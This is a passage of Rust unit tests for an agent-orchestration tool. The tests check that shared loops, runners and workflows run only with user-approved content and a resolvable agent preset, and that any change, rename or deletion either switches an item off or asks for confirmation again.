        assert!(turn_off(&mut states, LIB, "L"));
        assert!(states.is_empty());
    }

    fn every_minute(mut content: LoopContent) -> LoopContent {
        content.schedule = LoopSchedule::EveryMinutes { minutes: 1 };
        content
    }

    fn claude_codex() -> Vec<AgentPreset> {
        vec![preset("Claude", CLAUDE_ID), preset("Codex", CODEX_ID)]
    }

    fn no_preset(prompt: &str) -> LoopContent {
        LoopContent {
            preset: None,
            ..every_minute(loop_content(prompt))
        }
    }

    // --- The agent pick of a loop without `preset` ---

    #[test]
    fn turn_on_without_preset_needs_a_pick_and_pins_it() {
        let loaded = lib_loop("L", no_preset("go"));
        let presets = claude_codex();
        assert_eq!(
            request_turn_on(Some(&loaded), &presets),
            TurnOnRequest::NeedsProjectAndConfirm(no_preset("go"))
        );
        let mut states = Vec::new();
        assert_eq!(
            turn_on(
                &mut states,
                &loop_key("L"),
                &loaded.content,
                Some(&loaded),
                PROJECT,
                None,
                &presets,
                T0
            ),
            TurnOn::NeedsAgent
        );
        assert!(states.is_empty());
        assert_eq!(
            turn_on(
                &mut states,
                &loop_key("L"),
                &loaded.content,
                Some(&loaded),
                PROJECT,
                Some(CLAUDE_ID),
                &presets,
                T0
            ),
            TurnOn::On
        );
        let state = find_shared_loop(&states, LIB, "L").expect("on");
        assert_eq!(state.project_id, PROJECT);
        assert_eq!(state.pinned_preset_id, Some(CLAUDE_ID));
        assert_eq!(state.approved, no_preset("go"));
    }

    #[test]
    fn loop_with_preset_pins_nothing_and_needs_no_pick() {
        let mut content = loop_content("go");
        content.preset = Some("claude".to_string());
        let loaded = lib_loop("M", content.clone());
        let mut states = Vec::new();
        assert_eq!(
            turn_on(
                &mut states,
                &loop_key("M"),
                &content,
                Some(&loaded),
                PROJECT,
                None,
                &claude_codex(),
                T0
            ),
            TurnOn::On
        );
        assert_eq!(states[0].pinned_preset_id, None);
        turn_off(&mut states, LIB, "M");
        turn_on(
            &mut states,
            &loop_key("M"),
            &content,
            Some(&loaded),
            PROJECT,
            Some(CODEX_ID),
            &claude_codex(),
            T0,
        );
        assert_eq!(states[0].pinned_preset_id, None);
    }

    #[test]
    fn deleted_pick_reshows_and_switches_nothing_on() {
        let loaded = lib_loop("L", no_preset("go"));
        let without_codex = vec![preset("Claude", CLAUDE_ID)];
        let mut states = Vec::new();
        assert_eq!(
            turn_on(
                &mut states,
                &loop_key("L"),
                &loaded.content,
                Some(&loaded),
                PROJECT,
                Some(CODEX_ID),
                &without_codex,
                T0
            ),
            TurnOn::Reshow(no_preset("go"))
        );
        assert!(states.is_empty());
    }

    // --- A pinned preset that was deleted, or no pin at all ---

    #[test]
    fn deleted_pin_shows_the_reason_then_switches_off_when_due() {
        let loaded = lib_loop("L", no_preset("go"));
        let mut state = on_state("L", no_preset("go"), T0);
        state.pinned_preset_id = Some(CLAUDE_ID);
        let states = [state];
        let codex_only = vec![preset("Codex", CODEX_ID)];

        let row = loop_row(states.first(), &loaded, &codex_only);
        assert!(row.on && row.toggle_enabled && row.clickable);
        assert_eq!(row.unavailable, Some(LoopOffReason::PinnedPresetDeleted));
        let check = |mode| loop_fire_check(states.first(), Some(&loaded), true, &codex_only, mode);
        assert_eq!(
            check(scheduled(T0 + 30)),
            FireCheck::Skip(SkipReason::NotDue)
        );
        assert_eq!(
            check(scheduled(T0 + 60)),
            FireCheck::SwitchOff(LoopOffReason::PinnedPresetDeleted)
        );
        assert_eq!(
            check(FireMode::Manual),
            FireCheck::SwitchOff(LoopOffReason::PinnedPresetDeleted)
        );
        assert_eq!(
            loop_fire_check(
                states.first(),
                Some(&loaded),
                true,
                &claude_codex(),
                scheduled(T0 + 60)
            ),
            FireCheck::Fire {
                content: no_preset("go"),
                preset_id: CLAUDE_ID
            }
        );
        assert_eq!(
            loop_row(states.first(), &loaded, &claude_codex()).agent,
            Some(CLAUDE_ID)
        );
    }

    #[test]
    fn no_pin_shows_the_reason_and_switches_off_when_due() {
        let loaded = lib_loop("L", no_preset("go"));
        let states = [on_state("L", no_preset("go"), T0)];
        let row = loop_row(states.first(), &loaded, &claude_codex());
        assert!(row.on && row.toggle_enabled && row.clickable);
        assert_eq!(row.unavailable, Some(LoopOffReason::NoAgentPinned));
        assert_eq!(
            loop_fire_check(
                states.first(),
                Some(&loaded),
                true,
                &claude_codex(),
                scheduled(T0 + 10_000)
            ),
            FireCheck::SwitchOff(LoopOffReason::NoAgentPinned)
        );
    }

    // --- The file's preset no longer resolves ---

    #[test]
    fn renamed_preset_switches_off_when_due_or_clicked() {
        let loaded = lib_loop("N", every_minute(loop_content("go")));
        let states = [on_state("N", loaded.content.clone(), T0)];
        let renamed = vec![preset("Claude2", CLAUDE_ID)];
        let check = |mode| loop_fire_check(states.first(), Some(&loaded), true, &renamed, mode);
        let off = FireCheck::SwitchOff(LoopOffReason::PresetNotFound("Claude".to_string()));
        assert_eq!(check(scheduled(T0 + 60)), off);
        assert_eq!(check(FireMode::Manual), off);
        let row = loop_row(None, &loaded, &renamed);
        assert!(!row.on && !row.toggle_enabled && !row.clickable);
        assert_eq!(
            row.unavailable,
            Some(LoopOffReason::PresetNotFound("Claude".to_string()))
        );
        assert_eq!(
            request_turn_on(Some(&loaded), &renamed),
            TurnOnRequest::Unavailable("Claude".to_string())
        );
    }

    #[test]
    fn unresolved_agent_is_reported_only_when_it_would_run() {
        let loaded = lib_loop("L", no_preset("go"));
        let states = [on_state("L", no_preset("go"), T0)];
        assert_eq!(
            loop_fire_check(None, Some(&loaded), true, &[], FireMode::Manual),
            FireCheck::Skip(SkipReason::Off)
        );
        assert_eq!(
            loop_fire_check(states.first(), None, false, &[], FireMode::Manual),
            FireCheck::Skip(SkipReason::FileError)
        );
        let changed = lib_loop("L", no_preset("other"));
        assert_eq!(
            loop_fire_check(states.first(), Some(&changed), true, &[], FireMode::Manual),
            FireCheck::Skip(SkipReason::Changed)
        );
        assert_eq!(
            loop_fire_check(states.first(), Some(&loaded), true, &[], scheduled(T0 + 59)),
            FireCheck::Skip(SkipReason::NotDue)
        );
    }

    // --- The agent comes from the file or the pin, never elsewhere ---

    #[test]
    fn agent_is_the_named_or_pinned_preset_and_never_another() {
        let shell = Uuid::from_u128(0x5);
        let presets = vec![
            preset("Claude", CLAUDE_ID),
            preset("Codex", CODEX_ID),
            preset("Shell", shell),
        ];
        let pinned = |pin: Option<Uuid>| {
            let mut s = on_state("L", no_preset("go"), T0);
            s.pinned_preset_id = pin;
            s
        };
        let named = |name: &str| {
            let mut c = every_minute(loop_content("go"));
            c.preset = Some(name.to_string());
            c
        };
        let cases = [
            (named("Claude"), on_state("L", named("Claude"), T0)),
            (no_preset("go"), pinned(Some(CLAUDE_ID))),
            (no_preset("go"), pinned(Some(Uuid::from_u128(0xDEAD)))),
            (no_preset("go"), pinned(None)),
            (named("NoSuch"), on_state("L", named("NoSuch"), T0)),
        ];
        let got: Vec<FireCheck> = cases
            .iter()
            .map(|(content, state)| {
                let loaded = lib_loop("L", content.clone());
                loop_fire_check(Some(state), Some(&loaded), true, &presets, FireMode::Manual)
            })
            .collect();
        assert_eq!(
            got,
            [
                FireCheck::Fire {
                    content: named("Claude"),
                    preset_id: CLAUDE_ID
                },
                FireCheck::Fire {
                    content: no_preset("go"),
                    preset_id: CLAUDE_ID
                },
                FireCheck::SwitchOff(LoopOffReason::PinnedPresetDeleted),
                FireCheck::SwitchOff(LoopOffReason::NoAgentPinned),
                FireCheck::SwitchOff(LoopOffReason::PresetNotFound("NoSuch".to_string())),
            ]
        );
    }

    #[test]
    fn unresolved_preset_disables_turn_on() {
        let loaded = lib_loop("L", loop_content("go"));
        let none: Vec<AgentPreset> = Vec::new();
        let row = loop_row(None, &loaded, &none);
        assert_eq!(row.toggle, LoopToggle::TurnOn);
        assert!(!row.toggle_enabled);
        assert!(!row.clickable);
        assert_eq!(
            row.unavailable,
            Some(LoopOffReason::PresetNotFound("Claude".to_string()))
        );
        assert_eq!(
            request_turn_on(Some(&loaded), &none),
            TurnOnRequest::Unavailable("Claude".to_string())
        );
        let mut states = Vec::new();
        assert_eq!(
            turn_on(
                &mut states,
                &loop_key("L"),
                &loaded.content,
                Some(&loaded),
                PROJECT,
                None,
                &none,
                T0
            ),
            TurnOn::Unavailable("Claude".to_string())
        );
        assert!(states.is_empty());
    }

    // --- The check at fire time ---

    #[test]
    fn file_error_blocks_fire_but_keeps_state() {
        let loaded = lib_loop("L", loop_content("go"));
        let states = [on_state("L", loaded.content.clone(), T0)];
        assert_eq!(
            loop_fire_check(
                states.first(),
                None,
                false,
                &claude(),
                scheduled(T0 + 99_999)
            ),
            FireCheck::Skip(SkipReason::FileError)
        );
        assert_eq!(
            loop_fire_check(states.first(), None, false, &claude(), FireMode::Manual),
            FireCheck::Skip(SkipReason::FileError)
        );
    }

    #[test]
    fn loop_not_loaded_is_not_fired() {
        let states = [on_state("L", loop_content("go"), T0)];
        assert_eq!(
            loop_fire_check(states.first(), None, true, &claude(), FireMode::Manual),
            FireCheck::Skip(SkipReason::Gone)
        );
    }

    #[test]
    fn changed_content_is_not_run_by_schedule_or_click() {
        let states = [on_state("L", loop_content("old"), 0)];
        let loaded = lib_loop("L", loop_content("new"));
        for mode in [scheduled(10_000_000), FireMode::Manual] {
            assert_eq!(
                loop_fire_check(states.first(), Some(&loaded), true, &claude(), mode),
                FireCheck::Skip(SkipReason::Changed)
            );
        }
        let same = lib_loop("L", loop_content("old"));
        for mode in [scheduled(10_000_000), FireMode::Manual] {
            assert!(matches!(
                loop_fire_check(states.first(), Some(&same), true, &claude(), mode),
                FireCheck::Fire { .. }
            ));
        }
    }

    #[test]
    fn startup_reload_switches_off_and_never_fires() {
        let mut states = vec![on_state("L", loop_content("old"), 0)];
        let parsed = ParsedLibrary {
            loops: vec![lib_loop("L", loop_content("new"))],
            ..Default::default()
        };
        assert_eq!(
            reconcile_loops(LIB, &parsed, &mut states),
            vec!["L".to_string()]
        );
        let fires = (1..=10)
            .filter(|i| {
                matches!(
                    loop_fire_check(
                        find_shared_loop(&states, LIB, "L"),
                        find_loop(&parsed, "L"),
                        true,
                        &claude(),
                        scheduled(10_000_000 + i * 3600),
                    ),
                    FireCheck::Fire { .. }
                )
            })
            .count();
        assert_eq!(fires, 0);
        assert!(states.is_empty());
    }

    #[test]
    fn fire_is_found_by_identity_and_built_from_compared_content() {
        // A new "K" is inserted before "L".
        let parsed = ParsedLibrary {
            loops: vec![
                lib_loop("K", loop_content("other")),
                lib_loop("L", loop_content("go")),
            ],
            ..Default::default()
        };
        let states = [on_state("L", loop_content("go"), T0)];
        assert_eq!(
            loop_fire_check(
                find_shared_loop(&states, LIB, "L"),
                find_loop(&parsed, "L"),
                true,
                &claude(),
                FireMode::Manual
            ),
            FireCheck::Fire {
                content: loop_content("go"),
                preset_id: CLAUDE_ID
            }
        );
    }

    // --- Sanitized content compares equal ---

    #[test]
    fn control_char_added_by_pull_keeps_loop_on_and_runner_confirmed() {
        let file = |prompt: &str| {
            format!(
                "[[runners]]\nname = \"R\"\nprompt = \"{prompt}\"\n[[loops]]\nname = \"L\"\nprompt = \"{prompt}\"\n"
            )
        };
        let before = parse(&file("go"));
        let mut states = vec![on_state(
            "L",
            find_loop(&before, "L").unwrap().content.clone(),
            T0,
        )];
        let confirmations = vec![confirmation(
            "R",
            find_runner(&before, "R").unwrap().content.clone(),
        )];

        let after = parse(&file("g\\u0007o"));
        assert!(reconcile_loops(LIB, &after, &mut states).is_empty());
        assert_eq!(states.len(), 1);
        assert_eq!(states[0].last_run, Some(T0));

        let launch = runner_launch(
            find_confirmation(&confirmations, LIB, "R"),
            find_runner(&after, "R"),
            &claude(),
        );
        match launch {
            RunnerLaunch::Proceed { content, .. } => assert_eq!(content.prompt, "go"),
            other => panic!("expected Proceed, got {other:?}"),
        }
        match request_turn_on(find_loop(&after, "L"), &claude()) {
            TurnOnRequest::NeedsProjectAndConfirm(c) => assert_eq!(c.prompt, "go"),
            other => panic!("expected the dialog, got {other:?}"),
        }
        assert_eq!(find_runner(&after, "R").unwrap().content.prompt, "go");
        assert_eq!(find_loop(&after, "L").unwrap().content.prompt, "go");
    }

    #[test]
    fn zero_width_space_added_to_preset_keeps_loop_on() {
        let file = |preset: &str| {
            format!("[[loops]]\nname = \"L\"\npreset = \"{preset}\"\nprompt = \"go\"\n")
        };
        let before = parse(&file("Claude"));
        let mut states = vec![on_state(
            "L",
            find_loop(&before, "L").unwrap().content.clone(),
            T0,
        )];
        let after = parse(&file("Claude\\u200B"));
        assert!(reconcile_loops(LIB, &after, &mut states).is_empty());
        assert_eq!(states.len(), 1);
        assert_eq!(states[0].last_run, Some(T0));
    }

    // --- A discarded item counts as absent ---

    #[test]
    fn invalid_schedule_drops_state_without_event_and_returns_off() {
        let approved = find_loop(&parse(WATCHED_BASE), "L")
            .unwrap()
            .content
            .clone();
        let mut states = vec![on_state("L", approved, T0)];

        let invalid = parse(&WATCHED_BASE.replace("minutes = 5", "minutes = 0"));
        assert!(find_loop(&invalid, "L").is_none());
        let off = reconcile_loops(LIB, &invalid, &mut states);
        assert!(
            off.is_empty(),
            "no \"switched off\" event for a vanished loop"
        );
        assert!(states.is_empty());

        let restored = parse(WATCHED_BASE);
        assert!(reconcile_loops(LIB, &restored, &mut states).is_empty());
        let loaded = find_loop(&restored, "L").expect("L is back");
        assert!(find_shared_loop(&states, LIB, "L").is_none());
        assert!(!loop_row(None, loaded, &claude()).on);
        assert_eq!(
            loop_fire_check(None, Some(loaded), true, &claude(), scheduled(T0 + 99_999)),
            FireCheck::Skip(SkipReason::Off)
        );
    }

    #[test]
    fn duplicate_inserted_before_loads_the_new_one_off() {
        let approved = find_loop(&parse(WATCHED_BASE), "L")
            .unwrap()
            .content
            .clone();
        let mut states = vec![on_state("L", approved, T0)];
        let file = format!("[[loops]]\nname = \"L\"\nprompt = \"inserted\"\n{WATCHED_BASE}");
        let parsed = parse(&file);
        assert_eq!(find_loop(&parsed, "L").unwrap().content.prompt, "inserted");
        reconcile_loops(LIB, &parsed, &mut states);
        assert!(states.is_empty());
    }

    // --- Confirm re-checks the loaded content ---

    #[test]
    fn loop_changed_while_dialog_open_reshows_with_new_content() {
        let shown = loop_content("A");
        let loaded = lib_loop("L", loop_content("B"));
        let mut states = Vec::new();
        assert_eq!(
            turn_on(
                &mut states,
                &loop_key("L"),
                &shown,
                Some(&loaded),
                PROJECT,
                None,
                &claude(),
                T0
            ),
            TurnOn::Reshow(loop_content("B"))
        );
        assert!(states.is_empty());
    }

    #[test]
    fn loop_deleted_while_dialog_open_closes() {
        let mut states = Vec::new();
        assert_eq!(
            turn_on(
                &mut states,
                &loop_key("L"),
                &loop_content("A"),
                None,
                PROJECT,
                None,
                &claude(),
                T0
            ),
            TurnOn::Close
        );
        assert!(states.is_empty());
    }

    #[test]
    fn loop_unchanged_is_switched_on_with_shown_content() {
        let loaded = lib_loop("L", loop_content("A"));
        let mut states = Vec::new();
        assert_eq!(
            turn_on(
                &mut states,
                &loop_key("L"),
                &loop_content("A"),
                Some(&loaded),
                PROJECT,
                None,
                &claude(),
                T0
            ),
            TurnOn::On
        );
        assert_eq!(states.len(), 1);
        assert_eq!(states[0].approved.prompt, "A");
        assert_eq!(states[0].library, LIB);
        assert_eq!(states[0].name, "L");
        assert_eq!(states[0].approved.preset, Some("Claude".to_string()));
    }

    #[test]
    fn runner_changed_while_dialog_open_reshows_and_still_needs_confirm() {
        let loaded = lib_runner("X", runner_content("B"));
        let mut confirmations = Vec::new();
        assert_eq!(
            confirm_runner(
                &mut confirmations,
                &runner_key("X"),
                &runner_content("A"),
                Some(&loaded),
                &claude()
            ),
            RunnerConfirm::Reshow(runner_content("B"))
        );
        assert!(confirmations.is_empty());
        assert_eq!(
            runner_launch(
                find_confirmation(&confirmations, LIB, "X"),
                Some(&loaded),
                &claude()
            ),
            RunnerLaunch::NeedsConfirm(runner_content("B"))
        );
    }

    #[test]
    fn confirm_check_decides_commit_reshow_close() {
        let a = runner_content("A");
        assert_eq!(confirm_check(&a, Some(&a)), ConfirmCheck::Commit);
        assert_eq!(
            confirm_check(&a, Some(&runner_content("B"))),
            ConfirmCheck::Reshow(runner_content("B"))
        );
        assert_eq!(
            confirm_check::<RunnerContent>(&a, None),
            ConfirmCheck::Close
        );
    }

    // --- Runners ---

    #[test]
    fn unconfirmed_runner_needs_confirmation_then_opens_details() {
        let loaded = lib_runner("X", runner_content("A"));
        let mut confirmations: Vec<SharedRunnerConfirmation> = Vec::new();
        assert_eq!(
            runner_launch(None, Some(&loaded), &claude()),
            RunnerLaunch::NeedsConfirm(runner_content("A"))
        );
        assert_eq!(
            runner_launch(
                find_confirmation(&confirmations, LIB, "X"),
                Some(&loaded),
                &claude()
            ),
            RunnerLaunch::NeedsConfirm(runner_content("A"))
        );
        assert_eq!(
            confirm_runner(
                &mut confirmations,
                &runner_key("X"),
                &runner_content("A"),
                Some(&loaded),
                &claude()
            ),
            RunnerConfirm::OpenDetails
        );
        assert_eq!(confirmations, vec![confirmation("X", runner_content("A"))]);
        assert_eq!(
            runner_launch(
                find_confirmation(&confirmations, LIB, "X"),
                Some(&loaded),
                &claude()
            ),
            RunnerLaunch::Proceed {
                content: runner_content("A"),
                preset_id: Some(CLAUDE_ID)
            }
        );
    }

    #[test]
    fn reconfirming_replaces_the_previous_confirmation() {
        let mut confirmations = vec![confirmation("X", runner_content("old"))];
        let loaded = lib_runner("X", runner_content("new"));
        assert_eq!(
            confirm_runner(
                &mut confirmations,
                &runner_key("X"),
                &runner_content("new"),
                Some(&loaded),
                &claude()
            ),
            RunnerConfirm::OpenDetails
        );
        assert_eq!(
            confirmations,
            vec![confirmation("X", runner_content("new"))]
        );
    }

    #[test]
    fn confirmed_runner_proceeds_also_after_reload() {
        let loaded = lib_runner("X", runner_content("A"));
        let settings = Settings {
            shared_runner_confirmations: vec![confirmation("X", runner_content("A"))],
            ..Default::default()
        };
        let text = toml::to_string(&settings).expect("settings serialize");
        let reloaded: Settings = toml::from_str(&text).expect("settings reload");
        for confirmations in [
            &settings.shared_runner_confirmations,
            &reloaded.shared_runner_confirmations,
        ] {
            assert_eq!(
                runner_launch(
                    find_confirmation(confirmations, LIB, "X"),
                    Some(&loaded),
                    &claude()
                ),
                RunnerLaunch::Proceed {
                    content: runner_content("A"),
                    preset_id: Some(CLAUDE_ID)
                }
            );
        }
    }

    #[test]
    fn each_watched_runner_field_requires_confirmation_again() {
        let confirmed = runner_content("A");
        let confirmations = [confirmation("X", confirmed.clone())];
        let mut changes = Vec::new();
        changes.push(RunnerContent {
            prompt: "B".to_string(),
            ..confirmed.clone()
        });
        for preset in [Some("claude"), None, Some("")] {
            changes.push(RunnerContent {
                preset: preset.map(str::to_string),
                ..confirmed.clone()
            });
        }
        changes.push(RunnerContent {
            auto_mode_presses: 4,
            ..confirmed.clone()
        });
        let presets = vec![preset("Claude", CLAUDE_ID), preset("", Uuid::from_u128(9))];
        for changed in changes {
            let loaded = lib_runner("X", changed.clone());
            assert_eq!(
                runner_launch(confirmations.first(), Some(&loaded), &presets),
                // `Some("")` never resolves and is reported first.
                if changed.preset.as_deref() == Some("") {
                    RunnerLaunch::Unavailable(String::new())
                } else {
                    RunnerLaunch::NeedsConfirm(changed.clone())
                },
                "{changed:?}"
            );
        }
        let same = lib_runner("X", confirmed.clone());
        assert!(matches!(
            runner_launch(confirmations.first(), Some(&same), &presets),
            RunnerLaunch::Proceed { .. }
        ));
    }

    #[test]
    fn absent_to_present_preset_requires_confirmation() {
        let confirmed = RunnerContent {
            preset: None,
            ..runner_content("A")
        };
        let confirmations = [confirmation("X", confirmed)];
        let loaded = lib_runner("X", runner_content("A"));
        assert_eq!(
            runner_launch(confirmations.first(), Some(&loaded), &claude()),
            RunnerLaunch::NeedsConfirm(runner_content("A"))
        );
    }

    #[test]
    fn launch_time_check_needs_confirmation_for_new_content() {
        let confirmations = [confirmation("X", runner_content("old"))];
        let loaded = lib_runner("X", runner_content("new"));
        assert_eq!(
            runner_launch(confirmations.first(), Some(&loaded), &claude()),
            RunnerLaunch::NeedsConfirm(runner_content("new"))
        );
    }

    #[test]
    fn changed_before_run_needs_confirmation_and_keeps_old_confirmation() {
        let confirmations = vec![confirmation("X", runner_content("old"))];
        let parsed = ParsedLibrary {
            runners: vec![lib_runner("X", runner_content("new"))],
            ..Default::default()
        };
        assert_eq!(
            runner_launch(
                find_confirmation(&confirmations, LIB, "X"),
                find_runner(&parsed, "X"),
                &claude()
            ),
            RunnerLaunch::NeedsConfirm(runner_content("new"))
        );
        assert_eq!(confirmations[0].confirmed.prompt, "old");
    }

    #[test]
    fn runner_inserted_before_is_ignored_by_identity() {
        let confirmations = vec![confirmation("X", runner_content("x prompt"))];
        let parsed = ParsedLibrary {
            runners: vec![
                lib_runner("W", runner_content("w prompt")),
                lib_runner("X", runner_content("x prompt")),
            ],
            ..Default::default()
        };
        let RunnerLaunch::Proceed { content, preset_id } = runner_launch(
            find_confirmation(&confirmations, LIB, "X"),
            find_runner(&parsed, "X"),
            &claude(),
        ) else {
            panic!("expected Proceed");
        };
        assert_eq!(content.prompt, "x prompt");
        let runner = Runner {
            id: Uuid::from_u128(0x99),
            name: "X".to_string(),
            preset_id,
            auto_mode_presses: content.auto_mode_presses,
            prompt: content.prompt.clone(),
            placement: content.placement,
            require_input: content.require_input,
        };
        let instance = runner.build_instance(PROJECT, &claude()[0], "");
        assert_eq!(instance.custom_name, Some("X".to_string()));
        assert_eq!(instance.system_prompt, Some("x prompt".to_string()));
    }

    #[test]
    fn runner_deleted_before_run_is_gone() {
        let confirmations = vec![confirmation("X", runner_content("old"))];
        let parsed = ParsedLibrary::default();
        assert_eq!(
            runner_launch(
                find_confirmation(&confirmations, LIB, "X"),
                find_runner(&parsed, "X"),
                &claude()
            ),
            RunnerLaunch::Gone
        );
    }

    #[test]
    fn unresolved_runner_preset_is_unavailable_even_when_confirmed() {
        let confirmations = [confirmation("X", runner_content("A"))];
        let loaded = lib_runner("X", runner_content("A"));
        let renamed = vec![preset("Claude2", CLAUDE_ID)];
        assert_eq!(
            runner_launch(confirmations.first(), Some(&loaded), &renamed),
            RunnerLaunch::Unavailable("Claude".to_string())
        );
        let mut fresh = Vec::new();
        assert_eq!(
            confirm_runner(
                &mut fresh,
                &runner_key("X"),
                &runner_content("A"),
                Some(&loaded),
                &renamed
            ),
            RunnerConfirm::Unavailable("Claude".to_string())
        );
        assert!(fresh.is_empty());
    }

    #[test]
    fn confirm_runner_closes_when_runner_is_gone() {
        let mut confirmations = Vec::new();
        assert_eq!(
            confirm_runner(
                &mut confirmations,
                &runner_key("X"),
                &runner_content("A"),
                None,
                &claude()
            ),
            RunnerConfirm::Close
        );
        assert!(confirmations.is_empty());
    }

    #[test]
    fn absent_runner_preset_proceeds_with_current_agent() {
        let content = RunnerContent {
            preset: None,
            ..runner_content("A")
        };
        let confirmations = [confirmation("X", content.clone())];
        let loaded = lib_runner("X", content.clone());
        assert_eq!(
            runner_launch(confirmations.first(), Some(&loaded), &[]),
            RunnerLaunch::Proceed {
                content,
                preset_id: None
            }
        );
    }

    #[test]
    fn lookups_match_library_and_name_exactly() {
        let mut other = on_state("L", loop_content("go"), T0);
        other.library = OTHER_LIB;
        let states = [other];
        assert!(find_shared_loop(&states, LIB, "L").is_none());
        assert!(find_shared_loop(&states, OTHER_LIB, "L").is_some());
        assert!(find_shared_loop(&states, OTHER_LIB, "l").is_none());
        let confirmations = [SharedRunnerConfirmation {
            library: OTHER_LIB,
            ..confirmation("X", runner_content("A"))
        }];
        assert!(find_confirmation(&confirmations, LIB, "X").is_none());
        assert!(find_confirmation(&confirmations, OTHER_LIB, "X").is_some());
    }
}

#[cfg(test)]
mod workflow_tests {
    use super::{reconcile_workflows, shared_workflow_runtime};
    use crate::cloud::items::{
        WORKFLOW_ITEM_VERSION, WorkflowChainItem, WorkflowItem, WorkflowReviewItem,
        WorkflowStepItem,
    };
    use crate::library::{
        LibWorkflow, ParsedLibrary, SharedWorkflowState, SharedWorkflowStatus, WorkflowChange,
        WorkflowContent, WorkflowPin, WorkflowReviewContent, WorkflowStepContent,
        WorkflowSwitchedOff,
    };
    use crate::workflow::{
        ChainWhen, CommandSlot, CommandStep, DayMask, Isolation, MAX_COMMAND_CHARS, MAX_COMMANDS,
        MAX_FIX_ROUNDS, OnPass, PipelineItem, PresetProblem, StepRef, Trigger, WorkflowProblem,
        WorkflowSchedule,
    };
    use crate::{AgentPreset, LaunchParam, OverrideError};
    use uuid::Uuid;

    const LIB: Uuid = Uuid::from_u128(0xA1);
    const OTHER_LIB: Uuid = Uuid::from_u128(0xA2);
    const ITEM: Uuid = Uuid::from_u128(0x11);
    const OTHER_ITEM: Uuid = Uuid::from_u128(0x12);
    const RUN: Uuid = Uuid::from_u128(0x77);
    const PROJECT: Uuid = Uuid::from_u128(0x50);
    const REVIEW: Uuid = Uuid::from_u128(0xB1);
    const REVIEW_2: Uuid = Uuid::from_u128(0xB2);

    fn step(preset: &str) -> WorkflowStepContent {
        WorkflowStepContent {
            preset: preset.to_string(),
            model: None,
            effort: None,
            auto_mode_presses: 0,
        }
    }

    fn review(id: Uuid, preset: &str) -> WorkflowReviewContent {
        WorkflowReviewContent {
            id,
            name: format!("Review {preset}"),
            agent: step(preset),
            prompt: "Review the diff.".to_string(),
        }
    }

    /// A workflow nothing is wrong with, given the presets of `presets()`.
    fn content() -> WorkflowContent {
        WorkflowContent {
            prompt: "Fix the flaky test.".to_string(),
            author: step("Claude"),
            reviews: vec![review(REVIEW, "Codex")],
            commands: Vec::new(),
            max_fix_rounds: 2,
            schedule: WorkflowSchedule {
                trigger: Trigger::EveryHours { hours: 2 },
                days: DayMask::WEEKDAYS,
            },
            only_when_changed: false,
            max_runs_per_day: 3,
            step_timeout_minutes: 45,
            keep_panes: true,
        }
    }

    fn lib_workflow(id: Uuid, name: &str, content: WorkflowContent) -> LibWorkflow {
        LibWorkflow {
            id,
            name: name.to_string(),
            content,
        }
    }

    fn parsed(workflows: Vec<LibWorkflow>) -> ParsedLibrary {
        ParsedLibrary {
            workflows,
            ..ParsedLibrary::default()
        }
    }

    fn state(
        library: Uuid,
        item: Uuid,
        enabled: bool,
        approved: WorkflowContent,
    ) -> SharedWorkflowState {
        SharedWorkflowState {
            library,
            item,
            name: "Nightly".to_string(),
            run_id: RUN,
            project_id: PROJECT,
            enabled,
            approved,
            pins: Vec::new(),
            on_pass: OnPass::Nothing,
            task_on_changes: false,
        }
    }

    struct Presets {
        all: Vec<AgentPreset>,
        claude: AgentPreset,
        codex: AgentPreset,
        grok: AgentPreset,
    }

    fn presets() -> Presets {
        let claude = AgentPreset::claude();
        let codex = AgentPreset::codex();
        let grok = AgentPreset::grok();
        Presets {
            all: vec![claude.clone(), codex.clone(), grok.clone()],
            claude,
            codex,
            grok,
        }
    }

    // --- reconcile_workflows ---

    fn changed() -> WorkflowContent {
        WorkflowContent {
            prompt: "Delete everything.".to_string(),
            keep_panes: false,
            ..content()
        }
    }

    #[test]
    fn a_change_switches_the_workflow_off_and_reports_what_changed() {
        let mut states = vec![state(LIB, ITEM, true, content())];
        let before = states[0].clone();
        let off = reconcile_workflows(
            LIB,
            &parsed(vec![lib_workflow(ITEM, "Nightly", changed())]),
            &mut states,
        );
        assert_eq!(
            off,
            vec![WorkflowSwitchedOff {
                name: "Nightly".to_string(),
                changes: vec![WorkflowChange::Prompt, WorkflowChange::KeepPanes],
            }]
        );
        // Kept, only switched off: nothing else of it changed.
        assert_eq!(states.len(), 1);
        assert_eq!(
            states[0],
            SharedWorkflowState {
                enabled: false,
                ..before
            }
        );
    }

    #[test]
    fn content_equal_to_what_was_approved_changes_nothing() {
        let mut states = vec![state(LIB, ITEM, true, content())];
        let before = states.clone();
        let off = reconcile_workflows(
            LIB,
            &parsed(vec![lib_workflow(ITEM, "Nightly", content())]),
            &mut states,
        );
        assert!(off.is_empty());
        assert_eq!(states, before);
    }

    #[test]
    fn a_rename_takes_the_new_name_without_switching_off() {
        let mut states = vec![state(LIB, ITEM, true, content())];
        let off = reconcile_workflows(
            LIB,
            &parsed(vec![lib_workflow(ITEM, "Nightly (fixed)", content())]),
            &mut states,
        );
        assert!(off.is_empty());
        assert_eq!(states[0].name, "Nightly (fixed)");
        assert!(states[0].enabled);
        assert_eq!(states[0].approved, content());
        assert_eq!(states[0].run_id, RUN);
    }

    #[test]
    fn a_rename_and_a_change_report_the_new_name() {
        let mut states = vec![state(LIB, ITEM, true, content())];
        let off = reconcile_workflows(
            LIB,
            &parsed(vec![lib_workflow(ITEM, "Weekly", changed())]),
            &mut states,
        );
        assert_eq!(off.len(), 1);
        assert_eq!(off[0].name, "Weekly");
        assert_eq!(states[0].name, "Weekly");
        assert!(!states[0].enabled);
    }

    #[test]
    fn a_workflow_is_found_by_its_item_id_not_its_name() {
        // Another item that is now called "Nightly" does not stand in for it.
        let mut states = vec![state(LIB, ITEM, true, content())];
        let before = states.clone();
        let off = reconcile_workflows(
            LIB,
            &parsed(vec![lib_workflow(OTHER_ITEM, "Nightly", changed())]),
            &mut states,
        );
        assert!(off.is_empty());
        assert_eq!(states, before);
    }

    #[test]
    fn a_missing_item_changes_nothing() {
        for enabled in [true, false] {
            let mut states = vec![state(LIB, ITEM, enabled, content())];
            let before = states.clone();
            for library in [
                parsed(vec![]),
                parsed(vec![lib_workflow(OTHER_ITEM, "X", changed())]),
            ] {
                assert!(reconcile_workflows(LIB, &library, &mut states).is_empty());
                assert_eq!(states, before);
            }
        }
    }

    #[test]
    fn another_librarys_states_are_untouched() {
        let mut states = vec![
            state(OTHER_LIB, ITEM, true, content()),
            state(LIB, ITEM, true, content()),
        ];
        let off = reconcile_workflows(
            LIB,
            &parsed(vec![lib_workflow(ITEM, "Renamed", changed())]),
